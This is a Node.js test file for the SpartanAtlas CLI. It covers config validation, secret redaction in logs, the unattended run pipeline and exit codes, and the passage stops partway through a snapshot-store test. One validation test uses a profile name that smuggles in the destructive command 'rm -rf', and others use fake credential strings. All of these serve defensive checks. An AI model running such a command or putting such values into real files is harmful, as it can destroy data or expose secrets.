// Unattended use: the configuration file, the headless `run` pipeline, structured
// logging and `schedule print`. Every command is run as a user would run it, in a
// temporary folder, with fictional data only. Nothing here needs a browser (reports
// are written as HTML), signs in anywhere or contacts any service.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, utimesSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { CONFIG_FILE, CONFIG_SCHEMA, loadConfig, looksLikeCredentialKey, resolveSettings, sampleConfig, validateConfig } from '../src/automation/config.mjs';
import { AutomationError, ERROR_CODES, KEPT_ENTRIES, OMITTED, SECRET_MARK, createLogger, formatText, safeText, sanitize } from '../src/automation/log.mjs';
import { EXIT, RUN_SCHEMA, bindSnapshotApi, changeCounts, loadSnapshotApi, pruneRuns, resolveInventory, runPipeline, runStamp, selectionArgs } from '../src/automation/run.mjs';
import { scheduleText } from '../src/cli/automation.mjs';
import { normalizeAzureInventory } from '../src/providers/azure/normalize.mjs';
import { archifyPath } from '../src/render/archify.mjs';

const ROOT = join(fileURLToPath(import.meta.url), '..', '..');
const BIN = join(ROOT, 'bin', 'spartanatlas.mjs');
const GOV = join(ROOT, 'examples', 'azure-governance', 'inventory.json');
const BASELINE = join(ROOT, 'examples', 'azure-governance', 'baseline.json');
const VM_SUBNET = join(ROOT, 'examples', 'azure-vm-subnet', 'inventory.json');
const EMPTY = join(ROOT, 'test', 'fixtures', 'empty-inventory.json');
const haveArchify = existsSync(archifyPath());

const temp = (t) => { const dir = mkdtempSync(join(tmpdir(), 'spartanatlas-auto-')); t.after(() => rmSync(dir, { recursive: true, force: true })); return dir; };
const cli = (args, { cwd, env = {} } = {}) => {
  const r = spawnSync(process.execPath, [BIN, ...args], { cwd, encoding: 'utf8', timeout: 600_000, maxBuffer: 64 * 1024 * 1024, env: { ...process.env, ...env } });
  if (r.error) throw r.error;
  return { status: r.status, stdout: r.stdout, stderr: r.stderr };
};
const writeConfig = (dir, config) => writeFileSync(join(dir, CONFIG_FILE), JSON.stringify(config, null, 2));
const readJson = (p) => JSON.parse(readFileSync(p, 'utf8'));
/** Every file under `dir`, relative, sorted: used to show that a command wrote nothing. */
const tree = (dir) => {
  const out = [];
  const walk = (d, rel) => { for (const e of readdirSync(d, { withFileTypes: true })) { const r = rel ? `${rel}/${e.name}` : e.name; if (e.isDirectory()) walk(join(d, e.name), r); else out.push(`${r}:${statSync(join(d, e.name)).size}`); } };
  walk(dir, '');
  return out.sort();
};
const BASE = { schema: CONFIG_SCHEMA, diagrams: false, reports: ['summary', 'governance'], exports: ['csv'] };

// ---- Configuration ------------------------------------------------------------------------

test('config: the sample written by "config init" is valid and holds only fictional names', () => {
  const { problems, warnings } = validateConfig(sampleConfig());
  assert.deepEqual(problems, []);
  assert.deepEqual(warnings, []);
  assert.equal(sampleConfig().schema, 'spartanatlas.config/v1');
});

test('config: a key that looks like a credential is refused wherever it is, and its value is never repeated', () => {
  const secret = 'Zx9-hunter2-NOT-A-REAL-SECRET';
  for (const [where, config] of [
    ['top level', { ...BASE, clientSecret: secret }],
    ['in a profile', { ...BASE, profiles: { weekly: { password: secret } } }],
    ['in a selection', { ...BASE, profiles: { weekly: { selection: { apiKey: secret } } } }],
    ['under branding', { ...BASE, branding: { organisation: 'Contoso', token: secret } }],
    ['snake case', { ...BASE, snapshots: { store: 'snapshots', access_key: secret } }],
    ['nested object', { ...BASE, retention: { runs: 3, credentials: { user: 'a', value: secret } } }],
  ]) {
    const { problems } = validateConfig(config);
    assert.ok(problems.length >= 1, where);
    assert.equal(problems[0].code, 'SA_CONFIG_SECRET', `${where}: the credential problem comes first`);
    assert.match(problems[0].message, /looks like a credential|looks like a secret/);
    assert.ok(!JSON.stringify(problems).includes(secret), `${where}: the value is not repeated`);
  }
  for (const key of ['password', 'clientSecret', 'client_secret', 'apiKey', 'api-key', 'sshKey', 'token', 'accessToken', 'sasToken', 'connectionString', 'certificate', 'pfx', 'credentials', 'auth']) {
    assert.equal(looksLikeCredentialKey(key), true, key);
  }
  for (const key of ['schema', 'output', 'snapshots', 'store', 'diagrams', 'reports', 'exports', 'pdf', 'branding', 'organisation', 'organization', 'logo', 'retention', 'runs', 'days', 'profiles', 'description', 'selection', 'subscription', 'resourceGroup', 'resource', 'tags', 'discovery']) {
    assert.equal(looksLikeCredentialKey(key), false, `${key} is a setting, not a credential`);
  }
});

test('config: a value that looks like a secret is refused even under an ordinary key', () => {
  const cases = [
    { ...BASE, output: 'https://deploy:Sup3rSecretValue@files.contoso.example/out' },
    { ...BASE, profiles: { weekly: { description: 'DefaultEndpointsProtocol=https;AccountName=contoso;AccountKey=abc123def456ghi789==' } } },
    { ...BASE, profiles: { weekly: { selection: { tags: ['note=Bearer abcdefghijklmnopqrstuvwxyz012345'] } } } },
  ];
  for (const config of cases) {
    const { problems } = validateConfig(config);
    assert.equal(problems[0]?.code, 'SA_CONFIG_SECRET', JSON.stringify(Object.keys(config)));
    assert.match(problems[0].message, /not shown here/);
    for (const leaked of ['Sup3rSecretValue', 'abc123def456ghi789', 'abcdefghijklmnopqrstuvwxyz012345']) assert.ok(!JSON.stringify(problems).includes(leaked));
  }
});

test('config: shape problems are named with their path', () => {
  const problemsOf = (config) => validateConfig(config).problems.map((p) => `${p.path}: ${p.message}`).join('\n');
  assert.match(problemsOf({ diagrams: false }), /schema: Missing/);
  assert.match(problemsOf({ schema: 'spartanatlas.config/v2' }), /schema: Is "spartanatlas\.config\/v2"/);
  assert.match(problemsOf({ ...BASE, colour: 'blue' }), /colour: Unknown setting "colour"/);
  assert.match(problemsOf({ ...BASE, reports: 'summary' }), /reports: Must be a list/);
  assert.match(problemsOf({ ...BASE, exports: ['XLSX'] }), /exports\[0\]: Must be the name of an export format in lower case/);
  assert.match(problemsOf({ ...BASE, pdf: 'yes' }), /pdf: Must be true or false/);
  for (const jobs of [0, 65, 1.5, '4', true, null]) assert.match(problemsOf({ ...BASE, jobs }), /^jobs: Must be a whole number from 1 to 64/m, `jobs ${jobs}`);
  assert.match(problemsOf({ ...BASE, profiles: { weekly: { jobs: 0 } } }), /profiles\.weekly\.jobs: Must be a whole number from 1 to 64/);
  assert.deepEqual(validateConfig({ ...BASE, jobs: 1, profiles: { weekly: { jobs: 64 } } }).problems, []);
  assert.match(problemsOf({ ...BASE, retention: { runs: 0 } }), /retention\.runs: Must be a whole number, 1 or more/);
  assert.match(problemsOf({ ...BASE, snapshots: {} }), /snapshots\.store: Must be a non-empty text value/);
  assert.match(problemsOf({ ...BASE, branding: { logo: 'https://contoso.example/logo.png' } }), /branding\.logo: Must be the path of a file on this computer/);
  assert.match(problemsOf({ ...BASE, profiles: { 'bad name; rm -rf': {} } }), /profiles\.bad name; rm -rf: A profile name has letters, digits/);
  assert.match(problemsOf({ ...BASE, profiles: { weekly: { selection: { tags: 'env=prod' } } } }), /selection\.tags: Must be a list/);
  assert.match(problemsOf([]), /must be a JSON object/);
  // A report type or export format this version does not know is passed on, with a note: other
  // commands decide what they accept.
  const { problems, warnings } = validateConfig({ ...BASE, exports: ['csv', 'vsdx', 'futureformat'] });
  assert.deepEqual(problems, []);
  assert.match(warnings[0].message, /"futureformat" is not an export format this version knows/);
});

test('config: settings are the top level overridden by the profile, with paths relative to the file', (t) => {
  const dir = temp(t);
  writeConfig(dir, {
    ...BASE, output: 'runs', snapshots: { store: 'history' }, branding: { organization: 'Contoso Outfitters', logo: 'brand/logo.png' }, retention: { runs: 4, snapshots: 9 },
    profiles: { web: { selection: { resourceGroup: 'rg-prod-web', tags: ['env=prod'] }, reports: ['details'], pdf: true, discovery: 'discovery/web.json' } },
  });
  const loaded = loadConfig({ cwd: dir });
  const top = resolveSettings(loaded);
  assert.equal(top.output, join(dir, 'runs'));
  assert.equal(top.store, join(dir, 'history'));
  assert.deepEqual([top.diagrams, top.reports, top.exports, top.pdf], [false, ['summary', 'governance'], ['csv'], false]);
  assert.deepEqual(top.branding, { organisation: 'Contoso Outfitters', logo: join(dir, 'brand', 'logo.png') });
  assert.deepEqual(top.retention, { runs: 4, snapshots: 9, days: null });
  const web = resolveSettings(loaded, 'web');
  assert.deepEqual([web.profile, web.reports, web.exports, web.pdf], ['web', ['details'], ['csv'], true]);
  assert.deepEqual(web.selection, { subscription: null, resourceGroup: 'rg-prod-web', resource: null, tags: ['env=prod'] });
  assert.equal(web.discovery, join(dir, 'discovery', 'web.json'));
  assert.deepEqual(selectionArgs(web.selection), ['--resource-group=rg-prod-web', '--tag=env=prod']);
  assert.throws(() => resolveSettings(loaded, 'nope'), (err) => err instanceof AutomationError && err.code === 'SA_PROFILE_UNKNOWN' && err.exitCode === 2 && /Profiles: web/.test(err.message));
  assert.throws(() => resolveSettings(loaded, '__proto__'), (err) => err.code === 'SA_PROFILE_UNKNOWN');
  // No file: the defaults, relative to the working folder.
  const none = resolveSettings(loadConfig({ cwd: temp(t) }));
  assert.deepEqual([none.diagrams, none.reports, none.exports, none.pdf, none.store], [true, ['all'], ['all'], false, null]);
});

test('config: a selection may say account and group, which mean subscription and resourceGroup', (t) => {
  const settings = (selection) => resolveSettings({ config: { ...BASE, profiles: { p: { selection } } }, baseDir: ROOT }, 'p').selection;
  const azure = settings({ subscription: 'sub-prod', resourceGroup: 'rg-prod-web', tags: ['env=prod'] });
  const neutral = settings({ account: 'sub-prod', group: 'rg-prod-web', tags: ['env=prod'] });
  assert.deepEqual(neutral, azure);
  assert.deepEqual([azure.subscription, azure.resourceGroup], ['sub-prod', 'rg-prod-web']);
  assert.deepEqual(selectionArgs(neutral), selectionArgs(azure));
  assert.deepEqual(validateConfig({ ...BASE, profiles: { p: { selection: { account: 'sub-prod', group: 'rg-prod-web' } } } }).problems, []);
  // The command line: both spellings narrow a run to the same selection.
  const dir = temp(t);
  writeConfig(dir, { ...BASE, reports: [], exports: [] });
  const selectionOf = (option, out) => {
    const r = cli(['run', GOV, option, 'rg-prod-web', '--out', join(dir, out), '--no-diagrams'], { cwd: dir });
    assert.equal(r.status, 0, r.stderr);
    return readJson(join(dir, out, 'run.json')).settings.selection;
  };
  assert.deepEqual(selectionOf('--group', 'a'), selectionOf('--resource-group', 'b'));
  assert.equal(selectionOf('--group', 'c').resourceGroup, 'rg-prod-web');
});

test('config: a file that is missing, not JSON or unsafe stops with a code, and broken JSON is not quoted back', (t) => {
  const dir = temp(t);
  assert.throws(() => loadConfig({ path: 'nope.json', cwd: dir }), (err) => err.code === 'SA_CONFIG_NOT_FOUND' && err.exitCode === 2);
  writeFileSync(join(dir, CONFIG_FILE), '{ "schema": "spartanatlas.config/v1", "password": "Sup3rSecretValue" ');
  assert.throws(() => loadConfig({ cwd: dir }), (err) => err.code === 'SA_CONFIG_INVALID' && !err.message.includes('Sup3rSecretValue'));
  writeConfig(dir, { ...BASE, password: 'Sup3rSecretValue' });
  assert.throws(() => loadConfig({ cwd: dir }), (err) => err.code === 'SA_CONFIG_SECRET' && err.exitCode === 2 && !err.message.includes('Sup3rSecretValue'));
});

test('config init, show and validate on the command line', (t) => {
  const dir = temp(t);
  const init = cli(['config', 'init'], { cwd: dir });
  assert.equal(init.status, 0, init.stderr);
  assert.match(init.stdout, /Wrote spartanatlas\.config\.json/);
  assert.deepEqual(readJson(join(dir, CONFIG_FILE)), sampleConfig());
  // A second init leaves the file alone.
  writeConfig(dir, { ...BASE, output: 'mine' });
  const again = cli(['config', 'init'], { cwd: dir });
  assert.equal(again.status, 2);
  assert.match(again.stderr, /already exists\. It was left as it is.*\[SA_CONFIG_EXISTS\]/s);
  assert.equal(readJson(join(dir, CONFIG_FILE)).output, 'mine');
  assert.equal(cli(['config', 'init', '--force'], { cwd: dir }).status, 0);
  assert.deepEqual(readJson(join(dir, CONFIG_FILE)), sampleConfig());

  const valid = cli(['config', 'validate'], { cwd: dir });
  assert.equal(valid.status, 0, valid.stderr);
  assert.match(valid.stdout, /valid spartanatlas\.config\/v1\n {2}profiles: weekly, prod-web/);
  const shown = JSON.parse(cli(['config', 'show', '--profile', 'prod-web'], { cwd: dir }).stdout);
  assert.equal(shown.settings.selection.resourceGroup, 'rg-prod-web');
  assert.equal(shown.settings.branding.organisation, 'Contoso Outfitters');
  assert.equal(shown.settings.diagrams, false);

  writeConfig(dir, { ...BASE, profiles: { weekly: { clientSecret: 'Sup3rSecretValue' } }, colour: 1 });
  const bad = cli(['config', 'validate'], { cwd: dir });
  assert.equal(bad.status, 2);
  assert.match(bad.stderr, /profiles\.weekly\.clientSecret: "clientSecret" looks like a credential/);
  assert.match(bad.stderr, /colour: Unknown setting/);
  assert.match(bad.stderr, /\[SA_CONFIG_SECRET\]/);
  assert.ok(!bad.stderr.includes('Sup3rSecretValue') && !bad.stdout.includes('Sup3rSecretValue'));
  // Nothing to validate is an error, not a silent pass.
  const none = cli(['config', 'validate'], { cwd: temp(t) });
  assert.equal(none.status, 2);
  assert.match(none.stderr, /\[SA_CONFIG_NOT_FOUND\]/);
  assert.equal(cli(['config', 'frobnicate'], { cwd: dir }).status, 2);
});

// ---- Logging --------------------------------------------------------------------------------

test('log: secrets, inventory content and long or multi-line text never reach a log line', () => {
  const clean = sanitize({
    step: 'report', files: 3, ok: true,
    password: 'Sup3rSecretValue', clientSecret: 'abc', connection: 'Server=x;Password=hunter2secret;',
    url: 'https://user:hunter2secret@host.contoso.example/path',
    header: 'Bearer abcdefghijklmnopqrstuvwxyz0123456789',
    properties: { adminPassword: 'x', osProfile: { computerName: 'vm-web-01' } },
    resources: [{ name: 'vm-web-01' }], tags: { owner: 'someone' }, token: 'tok', value: 'anything',
    long: 'x'.repeat(5000), lines: 'first\nsecond\u001b[31m', when: new Date('2026-12-05T06:15:00Z'), error: new Error('boom AccountKey=abc123def456'),
    deep: { a: { b: { c: { d: { e: 1 } } } } }, many: Array.from({ length: 80 }, (_, i) => i),
  });
  const text = JSON.stringify(clean);
  for (const leaked of ['Sup3rSecretValue', 'hunter2secret', 'abcdefghijklmnopqrstuvwxyz0123456789', 'vm-web-01', 'someone', 'abc123def456', '"tok"', 'anything']) assert.ok(!text.includes(leaked), leaked);
  assert.equal(clean.password, SECRET_MARK);
  assert.equal(clean.clientSecret, SECRET_MARK);
  for (const key of ['properties', 'resources', 'tags', 'token', 'value']) assert.equal(clean[key], OMITTED, key);
  assert.deepEqual([clean.step, clean.files, clean.ok, clean.when], ['report', 3, true, '2026-12-05T06:15:00.000Z']);
  assert.ok(clean.long.length < 400 && /5000 characters/.test(clean.long));
  assert.ok(!/[\n\u001b]/.test(clean.lines), 'one line, no control characters');
  assert.equal(clean.error.name, 'Error');
  assert.equal(clean.many.length, 51);
  assert.equal(clean.deep.a.b.c, OMITTED);
  assert.equal(safeText('line one\nline two'), 'line one line two');
  assert.match(safeText('token is Bearer abcdefghijklmnopqrstuvwxyz0123456789'), /Bearer \[secret: value not shown\]/);
});

test('log: JSON lines carry time, level, step, message and data; a log file is private to its owner', (t) => {
  const dir = temp(t);
  const file = join(dir, 'logs', 'run.jsonl');
  const lines = [];
  const log = createLogger({ format: 'json', file, stream: { write: (s) => lines.push(s) }, now: () => new Date('2026-12-05T06:15:00Z') });
  log.info('report:summary', 'Step finished', { files: 2, password: 'Sup3rSecretValue' });
  log.warn('snapshot', 'First\nSecond');
  log.debug('run', 'not written at the default level');
  assert.equal(lines.length, 2);
  const first = JSON.parse(lines[0]);
  assert.deepEqual(first, { time: '2026-12-05T06:15:00.000Z', level: 'info', step: 'report:summary', message: 'Step finished', data: { files: 2, password: SECRET_MARK } });
  assert.deepEqual(Object.keys(JSON.parse(lines[1])), ['time', 'level', 'step', 'message']);
  assert.equal(readFileSync(file, 'utf8'), lines.join(''));
  if (process.platform !== 'win32') assert.equal(statSync(file).mode & 0o777, 0o600);
  assert.equal(formatText(first), '2026-12-05T06:15:00.000Z INFO  [report:summary] Step finished files=2 password="[secret: value not shown]"');
  assert.throws(() => createLogger({ format: 'xml' }), (err) => err.code === 'SA_USAGE');
  // Every documented code has a description, and docs/automation.md lists every one of them.
  const doc = readFileSync(join(ROOT, 'docs', 'automation.md'), 'utf8');
  for (const code of Object.keys(ERROR_CODES)) assert.ok(doc.includes(`\`${code}\``), `${code} is documented`);
});

// ---- The pipeline -----------------------------------------------------------------------------

test('run: one command writes the configured reports and exports, a snapshot and run.json', (t) => {
  const dir = temp(t);
  writeConfig(dir, { ...BASE, output: 'runs', snapshots: { store: 'history' }, branding: { organisation: 'Contoso Outfitters' } });
  const programRuns = existsSync(join(ROOT, 'out', 'runs'));
  const r = cli(['run', BASELINE, '--log-format', 'json'], { cwd: dir });
  assert.equal(r.status, 0, r.stderr + r.stdout);
  // Security review F8: the configuration here is the one in the current folder, not one named with --config,
  // so run says that it is used, as report and the other commands do. Nothing else is written to stderr.
  assert.equal(r.stderr, 'spartanatlas: using ./spartanatlas.config.json from the current folder (run settings). --no-config ignores it.\n');
  const log = r.stdout.trim().split('\n').map((l) => JSON.parse(l));
  for (const e of log) assert.deepEqual(Object.keys(e).filter((k) => k !== 'data'), ['time', 'level', 'step', 'message']);
  assert.equal(log[0].message, 'Run started');
  assert.equal(log.at(-1).message, 'Run finished');

  const last = readJson(join(dir, 'runs', 'last-run.json'));
  const run = readJson(join(last.output, 'run.json'));
  assert.deepEqual(run, last);
  assert.equal(run.schema, RUN_SCHEMA);
  assert.equal(run.schema, 'spartanatlas.run/v1');
  assert.deepEqual([run.status, run.exitCode, run.profile], ['ok', 0, null]);
  assert.match(run.runId, /^\d{8}-\d{6}Z$/);
  // The temporary folder can be reached through a link (/var is /private/var on macOS), and the
  // command reports the folder it really wrote to: compare the two as resolved paths.
  assert.equal(realpathSync(run.output), realpathSync(join(dir, 'runs', run.runId)));
  assert.equal(run.inventory.file, 'baseline.json');
  assert.match(run.inventory.sha256, /^[0-9a-f]{64}$/);
  const graph = normalizeAzureInventory(readFileSync(BASELINE, 'utf8'), { sourcePath: 'baseline.json' });
  assert.equal(run.inventory.resources, graph.nodes.filter((n) => n.status === 'resolved').length);
  assert.equal(run.settings.organisation, 'Contoso Outfitters');
  assert.deepEqual(run.steps.map((s) => `${s.id}:${s.status}`), ['diagrams:skipped', 'report:summary:ok', 'report:governance:ok', 'export:ok', 'snapshot:ok', 'compare:skipped']);
  for (const s of run.steps) {
    assert.equal(typeof s.durationMs, 'number');
    for (const f of s.outputs) assert.equal(statSync(join(run.output, f.path)).size, f.bytes, f.path);
  }
  assert.deepEqual(run.steps[1].outputs.map((f) => f.path), ['reports/summary.html']);
  assert.equal(run.steps[1].entry, 'reports/summary.html');
  assert.ok(run.steps[3].outputs.length >= 3 && run.steps[3].outputs.every((f) => f.path.startsWith('exports/csv/')));
  assert.match(run.snapshot.id, /^\d{8}T\d{6}Z-[0-9a-f]{8}$/);
  assert.equal(run.snapshot.previous, null);
  assert.ok(existsSync(join(dir, 'history', 'inventories', `${run.snapshot.id}.json`)));
  assert.deepEqual(run.warnings, []);

  // The second run, on the later inventory, is compared with the first.
  const second = cli(['run', GOV, '--log-format', 'json'], { cwd: dir });
  assert.equal(second.status, 0, second.stderr);
  const run2 = readJson(join(dir, 'runs', 'last-run.json'));
  assert.equal(run2.snapshot.previous, run.snapshot.id);
  assert.deepEqual(run2.steps.slice(-3).map((s) => `${s.id}:${s.status}`), ['snapshot:ok', 'compare:summary:ok', 'compare:ok']);
  assert.ok(existsSync(join(run2.output, 'changes', 'change-report.html')));
  assert.equal(run2.snapshot.changes.identical, false);
  assert.equal(typeof run2.snapshot.changes.resources.added, 'number');
  assert.deepEqual(Object.keys(run2.snapshot.changes).sort(), ['containers', 'findings', 'identical', 'joinedFilter', 'leftFilter', 'links', 'notCompared', 'propertyChanges', 'resources', 'roleAssignments']); // containers, notCompared: added with fix round 1 (CR-22)
  // The log names files, counts and codes; never a resource, a group or a subscription from the inventory.
  const logged = r.stdout + second.stdout;
  for (const n of [...new Set(graph.nodes.map((x) => x.name))]) assert.ok(!logged.includes(n), `the log does not name ${n}`);
  for (const g of graph.groups) assert.ok(!logged.includes(g.name), `the log does not name ${g.name}`);
  assert.ok(!logged.includes('11111111-1111-1111-1111-111111111111'));
  // Everything was written under the folder the command ran in.
  assert.equal(existsSync(join(ROOT, 'out', 'runs')), programRuns, 'nothing was written into the program folder');
  assert.ok(!existsSync(join(ROOT, 'history')));
});

test('run: a profile narrows the run; --out writes into one folder; a folder of inventories gives the newest', (t) => {
  const dir = temp(t);
  writeConfig(dir, { ...BASE, profiles: { web: { description: 'One group', selection: { resourceGroup: 'rg-prod-web' }, reports: ['details'], exports: [] } } });
  const inv = join(dir, 'inventories');
  mkdirSync(inv);
  writeFileSync(join(inv, 'older.json'), readFileSync(BASELINE));
  writeFileSync(join(inv, 'newer.json'), readFileSync(GOV));
  writeFileSync(join(inv, 'notes.txt'), 'not an inventory');
  utimesSync(join(inv, 'older.json'), new Date('2026-11-14T00:00:00Z'), new Date('2026-11-14T00:00:00Z'));
  utimesSync(join(inv, 'newer.json'), new Date('2026-12-05T00:00:00Z'), new Date('2026-12-05T00:00:00Z'));
  assert.equal(resolveInventory('inventories', dir).path, join(inv, 'newer.json'));

  const r = cli(['run', 'inventories', '--profile', 'web', '--out', 'latest'], { cwd: dir });
  assert.equal(r.status, 0, r.stderr + r.stdout);
  const run = readJson(join(dir, 'latest', 'run.json'));
  assert.deepEqual([run.profile, run.runId, run.inventory.file], ['web', null, 'newer.json']);
  assert.deepEqual(run.steps.map((s) => `${s.id}:${s.status}`), ['diagrams:skipped', 'report:details:ok', 'export:skipped', 'snapshot:skipped']);
  const full = normalizeAzureInventory(readFileSync(GOV, 'utf8'), { sourcePath: 'x' });
  assert.ok(run.inventory.resources > 0 && run.inventory.resources < full.nodes.length, 'counts are those of the selection');
  const html = readFileSync(join(dir, 'latest', 'reports', 'details.html'), 'utf8');
  assert.match(html, /rg-prod-web/);
  assert.ok(!existsSync(join(dir, 'out')), 'with --out nothing goes to the default output folder');
  // Text log lines on stdout.
  assert.match(r.stdout, /^\d{4}-\d\d-\d\dT[\d:.]+Z INFO {2}\[run\] Newest inventory in the folder chosen inventoryFile=newer\.json\n\d{4}-\d\d-\d\dT[\d:.]+Z INFO {2}\[run\] Run started /);
});

test('run: diagrams are written when asked for', { skip: !haveArchify && 'Archify not installed (npm run setup)', timeout: 300_000 }, (t) => {
  const dir = temp(t);
  writeConfig(dir, { schema: CONFIG_SCHEMA, diagrams: true, reports: [], exports: [] });
  const r = cli(['run', VM_SUBNET, '--out', 'o', '--quiet', '--log-file', 'run.log'], { cwd: dir });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout, '', '--quiet: the log goes to the file only');
  const run = readJson(join(dir, 'o', 'run.json'));
  assert.equal(run.steps[0].id, 'diagrams');
  assert.equal(run.steps[0].status, 'ok');
  assert.equal(run.steps[0].entry, 'diagrams/index.html');
  assert.match(readFileSync(join(dir, 'o', 'diagrams', 'index.html'), 'utf8'), /<svg/);
  assert.match(readFileSync(join(dir, 'run.log'), 'utf8'), /\[diagrams\] Step finished status=ok/);
});

test('run: exit codes tell a scheduler what happened', (t) => {
  const dir = temp(t);
  writeConfig(dir, BASE);
  const run = (args, cwd = dir) => cli(['run', ...args], { cwd });
  // 2: usage and configuration. Nothing runs.
  for (const [args, code] of [[[], 'SA_USAGE'], [[GOV, '--profile', 'nope'], 'SA_PROFILE_UNKNOWN'], [[GOV, '--config', 'missing.json'], 'SA_CONFIG_NOT_FOUND'], [[GOV, '--log-format', 'xml'], 'SA_USAGE'], [[GOV, '--quiet'], 'SA_USAGE']]) {
    const r = run(args);
    assert.equal(r.status, 2, `${args.join(' ')}\n${r.stderr}`);
    assert.match(r.stderr, new RegExp(`^spartanatlas: [\\s\\S]*\\[${code}\\]\\n$`));
  }
  // --jobs follows the rule of render and is checked before any step starts; so is "jobs" in the file.
  for (const bad of ['0', '65', '1.5', 'many', '-1']) {
    const r = run([GOV, `--jobs=${bad}`, '--no-diagrams']);
    assert.equal(r.status, 2, `--jobs ${bad}\n${r.stderr}`);
    assert.match(r.stderr, /--jobs must be a whole number from 1 to 64[\s\S]*\[SA_USAGE\]\n$/);
  }
  const jobsDir = temp(t);
  writeConfig(jobsDir, { ...BASE, jobs: 0 });
  const badFile = run([GOV], jobsDir);
  assert.equal(badFile.status, 2, badFile.stderr);
  assert.match(badFile.stderr, /jobs: Must be a whole number from 1 to 64[\s\S]*\[SA_CONFIG_INVALID\]/);
  assert.ok(!existsSync(join(jobsDir, 'out')));
  // 3: nothing to read, or nothing selected. Nothing is produced.
  const invalid = join(dir, 'not-an-inventory.json');
  writeFileSync(invalid, '{"hello":"world"}');
  mkdirSync(join(dir, 'empty-folder'));
  for (const [args, code] of [[['nope.json'], 'SA_INVENTORY_NOT_FOUND'], [['empty-folder'], 'SA_INVENTORY_NOT_FOUND'], [[EMPTY], 'SA_INVENTORY_EMPTY'], [[invalid], 'SA_INVENTORY_INVALID'], [[GOV, '--resource-group', 'rg-nope'], 'SA_SELECTION_EMPTY']]) {
    const r = run(args);
    assert.equal(r.status, 3, `${args.join(' ')}\n${r.stderr}`);
    assert.match(r.stderr, new RegExp(`\\[${code}\\]`));
  }
  assert.ok(!existsSync(join(dir, 'out')), 'no output folder for a run that never started');
  // The reason names a resource group on the terminal, but the log line does not.
  const sel = run([GOV, '--resource-group', 'rg-nope', '--log-format', 'json']);
  assert.match(sel.stderr, /rg-prod-web/);
  assert.ok(!sel.stdout.includes('rg-prod-web'));
  assert.equal(JSON.parse(sel.stdout.trim().split('\n').at(-1)).data.code, 'SA_SELECTION_EMPTY');

  // 4: a step failed; the other outputs were still written and run.json says which.
  const partial = temp(t);
  writeConfig(partial, { ...BASE, reports: ['summary', 'nosuchreport'] });
  const p = run([GOV, '--out', 'o', '--log-format', 'json'], partial);
  assert.equal(p.status, 4, p.stderr);
  const summary = readJson(join(partial, 'o', 'run.json'));
  assert.deepEqual([summary.status, summary.exitCode], ['partial', 4]);
  assert.deepEqual(summary.steps.map((s) => `${s.id}:${s.status}`), ['diagrams:skipped', 'report:summary:ok', 'report:nosuchreport:failed', 'export:ok', 'snapshot:skipped']);
  const failed = summary.steps[2];
  assert.equal(failed.errorCode, 'SA_STEP_FAILED');
  assert.equal(failed.exitCode, 1);
  assert.match(failed.message, /--type must be one of/);
  assert.deepEqual(summary.warnings.map((w) => w.code), ['SA_STEP_FAILED']);
  assert.ok(existsSync(join(partial, 'o', 'reports', 'summary.html')));
  assert.match(p.stderr, /spartanatlas: report:nosuchreport: /);
  assert.equal(JSON.parse(p.stdout.trim().split('\n').at(-1)).data.exitCode, 4);

  // 5: outputs written, but the snapshot could not be saved (the store path is a file).
  const snap = temp(t);
  writeFileSync(join(snap, 'history'), 'a file where the store should be');
  writeConfig(snap, { ...BASE, snapshots: { store: 'history' } });
  const s = run([GOV, '--out', 'o'], snap);
  assert.equal(s.status, 5, s.stderr + s.stdout);
  const snapRun = readJson(join(snap, 'o', 'run.json'));
  assert.deepEqual([snapRun.exitCode, snapRun.steps.at(-1).id, snapRun.steps.at(-1).status, snapRun.steps.at(-1).errorCode], [5, 'snapshot', 'failed', 'SA_SNAPSHOT_FAILED']);
  assert.ok(existsSync(join(snap, 'o', 'reports', 'summary.html')));
  assert.equal(readFileSync(join(snap, 'history'), 'utf8'), 'a file where the store should be');
  assert.deepEqual(EXIT, { OK: 0, ERROR: 1, USAGE: 2, INVENTORY: 3, PARTIAL: 4, SNAPSHOT: 5 });
});

test('run: without the snapshot feature the run degrades with a clear message and exit code 5', async (t) => {
  const dir = temp(t);
  const settings = resolveSettings({ config: { ...BASE, reports: ['summary'], exports: [], snapshots: { store: 'history' } }, baseDir: dir });
  const graph = normalizeAzureInventory(readFileSync(GOV, 'utf8'), { sourcePath: 'inventory.json' });
  const logger = createLogger({ stream: null });
  const told = [];
  const { exitCode, summary } = await runPipeline({
    inventoryPath: GOV, settings, graph, reportTypes: ['summary'], logger, outDir: join(dir, 'o'), cwd: dir,
    snapshots: { api: null, reason: 'This copy of SpartanAtlas has no snapshot store (src/snapshot/store.mjs is missing).' },
    onProblem: (step, message) => told.push(`${step}: ${message}`),
  });
  assert.equal(exitCode, 5);
  const step = summary.steps.at(-1);
  assert.deepEqual([step.id, step.status, step.errorCode], ['snapshot', 'unavailable', 'SA_SNAPSHOT_UNAVAILABLE']);
  assert.match(step.message, /has no snapshot store.*No snapshot was saved and nothing was compared\. Everything else was written\./);
  assert.equal(summary.steps[1].status, 'ok');
  assert.equal(summary.snapshot, null);
  assert.equal(told.length, 1);
  assert.ok(!existsSync(join(dir, 'history')));
  assert.equal(logger.entries.find((e) => e.step === 'snapshot').data.code, 'SA_SNAPSHOT_UNAVAILABLE');
  // The binding needs the store's three plain functions and nothing else.
  assert.equal(bindSnapshotApi({}), null);
  assert.equal(bindSnapshotApi({ saveSnapshot() {}, listSnapshots() {} }), null);
  assert.deepEqual(Object.keys(bindSnapshotApi({ saveSnapshot() {}, listSnapshots() {}, pruneSnapshots() {} })), ['list', 'save', 'beyondRetention']);
});

test('run: the real snapshot store, end to end: save, previous, retention counted but never applied, and a held lock', async (t) => {
  const dir = temp(t);
  const storeDir = join(dir, 'history');
  const store = await import('../src/snapshot/store.mjs');
  const { api, reason } = await loadSnapshotApi();
  assert.equal(reason, null);
  assert.deepEqual(api.list(storeDir), [], 'a store that does not exist yet lists nothing');
  const first = api.save(storeDir, BASELINE, { label: 'weekly' });
  assert.deepEqual([first.existing, first.previous, first.total, first.label], [false, null, 1, 'weekly']);
  assert.match(first.id, store.ID_PATTERN);
